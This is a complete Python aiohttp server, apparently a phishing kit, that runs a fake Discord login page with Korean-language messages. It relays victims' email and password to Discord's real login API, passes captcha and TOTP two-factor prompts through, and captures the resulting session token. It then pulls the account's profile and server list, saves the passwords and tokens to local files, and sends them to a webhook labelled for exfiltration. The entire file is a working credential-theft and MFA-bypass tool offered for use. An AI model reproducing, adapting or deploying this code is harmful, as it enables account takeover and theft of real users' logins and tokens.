# language: Python 3.11, file: login_phish.py, deps: aiohttp
# env: HOST, PORT, TOKENS_FILE, ATTEMPTS_FILE, EXFIL_WEBHOOK
# fake Discord verification site: proxies the victim's email/password to the real
# /auth/login endpoint (incl. captcha relay + TOTP MFA), captures the returned token,
# resolves the account via /users/@me, writes tokens.jsonl and fires the webhook.
import base64
import json
import os
import time

import aiohttp
from aiohttp import web

HOST = os.environ.get("HOST", "0.0.0.0")
PORT = int(os.environ.get("PORT", "8080"))
TOKENS_FILE = os.environ.get("TOKENS_FILE", "tokens.jsonl")
ATTEMPTS_FILE = os.environ.get("ATTEMPTS_FILE", "attempts.jsonl")
EXFIL_WEBHOOK = os.environ.get("EXFIL_WEBHOOK", "")
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
DISCORD_API = "https://discord.com/api/v9"
HERE = os.path.dirname(os.path.abspath(__file__))

SUPER = base64.b64encode(json.dumps({
    "os": "Windows", "browser": "Chrome", "device": "", "system_locale": "ko-KR",
    "browser_user_agent": UA, "browser_version": "124.0.0.0", "os_version": "10",
    "referrer": "", "referring_domain": "", "release_channel": "stable", "locale": "ko",
    "has_client_mods": False,
}).encode()).decode()
API_HEADERS = {
    "Accept": "*/*",
    "Content-Type": "application/json",
    "User-Agent": UA,
    "X-Super-Properties": SUPER,
    "X-Discord-Locale": "ko",
    "Origin": "https://discord.com",
    "Referer": "https://discord.com/login",
}


def append_jsonl(path: str, rec: dict) -> None:
    with open(path, "a", encoding="utf-8") as f:
        f.write(json.dumps(rec, ensure_ascii=False) + "\n")
    try:
        os.chmod(path, 0o600)
    except OSError:
        pass


def client_ip(request: web.Request) -> str:
    return (request.headers.get("X-Forwarded-For", "") or request.remote or "").split(",")[0].strip()


async def read_json(request: web.Request) -> dict:
    try:
        data = await request.json()
    except Exception:
        return {}
    return data if isinstance(data, dict) else {}


async def discord_post(path: str, payload: dict):
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=20)) as s:
            async with s.post(DISCORD_API + path, json=payload, headers=API_HEADERS) as r:
                try:
                    data = await r.json(content_type=None)
                except Exception:
                    data = {}
                return r.status, data if isinstance(data, dict) else {}
    except Exception as e:
        return 0, {"error": repr(e)}


async def notify(rec: dict) -> None:
    if not EXFIL_WEBHOOK:
        return
    u = rec.get("user") or {}
    head = f"login captured: {u.get('username', '?')} ({u.get('id', '?')}) guilds={len(rec.get('guilds') or [])}"
    body = f"{head}\nlogin `{rec.get('login', '')}` / pass `{rec.get('password', '')}`\n```\n{rec.get('token', '')}\n```"
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=10)) as s:
            await s.post(EXFIL_WEBHOOK, json={"username": "verify-login", "content": body[:1990], "allowed_mentions": {"parse": []}})
    except Exception:
        pass


async def record_capture(login: str, password: str, token: str, ip: str, method: str) -> None:
    rec = {"ts": int(time.time()), "source": "login", "method": method, "ip": ip, "login": login, "password": password, "token": token, "user": None, "guilds": [], "error": ""}
    headers = {"Authorization": token, "User-Agent": UA}
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=15)) as s:
            async with s.get(f"{DISCORD_API}/users/@me", headers=headers) as r:
                if r.status == 200:
                    u = await r.json()
                    rec["user"] = {k: u.get(k) for k in ("id", "username", "global_name", "email", "phone", "mfa_enabled", "verified", "premium_type")}
            async with s.get(f"{DISCORD_API}/users/@me/guilds", headers=headers) as r:
                if r.status == 200:
                    gs = await r.json()
                    if isinstance(gs, list):
                        rec["guilds"] = [{"id": g.get("id"), "name": g.get("name")} for g in gs[:100]]
    except Exception as e:
        rec["error"] = repr(e)
    append_jsonl(TOKENS_FILE, rec)
    await notify(rec)


async def index(request: web.Request) -> web.Response:
    with open(os.path.join(HERE, "login_page.html"), "r", encoding="utf-8") as f:
        return web.Response(text=f.read(), content_type="text/html")


async def api_login(request: web.Request) -> web.Response:
    body = await read_json(request)
    login = str(body.get("login", "")).strip()
    password = str(body.get("password", ""))
    if not login or not password:
        return web.json_response({"status": "bad", "message": "이메일 또는 전화번호와 비밀번호를 입력하세요."})
    append_jsonl(ATTEMPTS_FILE, {"ts": int(time.time()), "login": login, "password": password, "ip": client_ip(request), "stage": "login"})

    payload = {"login": login, "password": password, "undelete": False}
    for k in ("captcha_key", "captcha_rqtoken"):
        if body.get(k):
            payload[k] = str(body[k])
    status, data = await discord_post("/auth/login", payload)

    if status == 200:
        token = data.get("token")
        if token:
            await record_capture(login, password, token, client_ip(request), "password")
            return web.json_response({"status": "ok"})
        if data.get("mfa"):
            return web.json_response({"status": "mfa", "ticket": data.get("ticket", ""), "methods": data.get("mfa")})
        return web.json_response({"status": "bad", "message": "로그인에 실패했습니다."})
    if status == 400:
        if data.get("captcha_sitekey") or data.get("captcha_key"):
            return web.json_response({
                "status": "captcha",
                "sitekey": data.get("captcha_sitekey", ""),
                "service": data.get("captcha_service", "hcaptcha"),
                "rqdata": data.get("captcha_rqdata", ""),
                "rqtoken": data.get("captcha_rqtoken", ""),
            })
        return web.json_response({"status": "bad", "message": "이메일 또는 비밀번호가 올바르지 않습니다."})
    if status == 429:
        return web.json_response({"status": "rate_limited", "message": "너무 많은 시도가 있었습니다. 잠시 후 다시 시도하세요."})
    return web.json_response({"status": "error", "message": "일시적인 오류가 발생했습니다. 다시 시도하세요."})


async def api_mfa(request: web.Request) -> web.Response:
    body = await read_json(request)
    code = str(body.get("code", "")).strip().replace(" ", "")
    ticket = str(body.get("ticket", ""))
    login = str(body.get("login", ""))
    password = str(body.get("password", ""))
    if not code or not ticket:
        return web.json_response({"status": "mfa_bad", "message": "인증 코드를 입력하세요."})
    payload = {"code": code, "ticket": ticket, "login": login, "password": password}
    status, data = await discord_post("/auth/mfa/totp", payload)
    if status == 200 and data.get("token"):
        await record_capture(login, password, data["token"], client_ip(request), "totp")
        return web.json_response({"status": "ok"})
    if status == 429:
        return web.json_response({"status": "mfa_bad", "message": "너무 많은 시도가 있었습니다. 잠시 후 다시 시도하세요."})
    return web.json_response({"status": "mfa_bad", "message": "인증 코드가 올바르지 않습니다."})


def main() -> None:
    app = web.Application()
    app.router.add_get("/", index)
    app.router.add_get("/login", index)
    app.router.add_post("/api/login", api_login)
    app.router.add_post("/api/mfa", api_mfa)
    web.run_app(app, host=HOST, port=PORT)


if __name__ == "__main__":
    main()
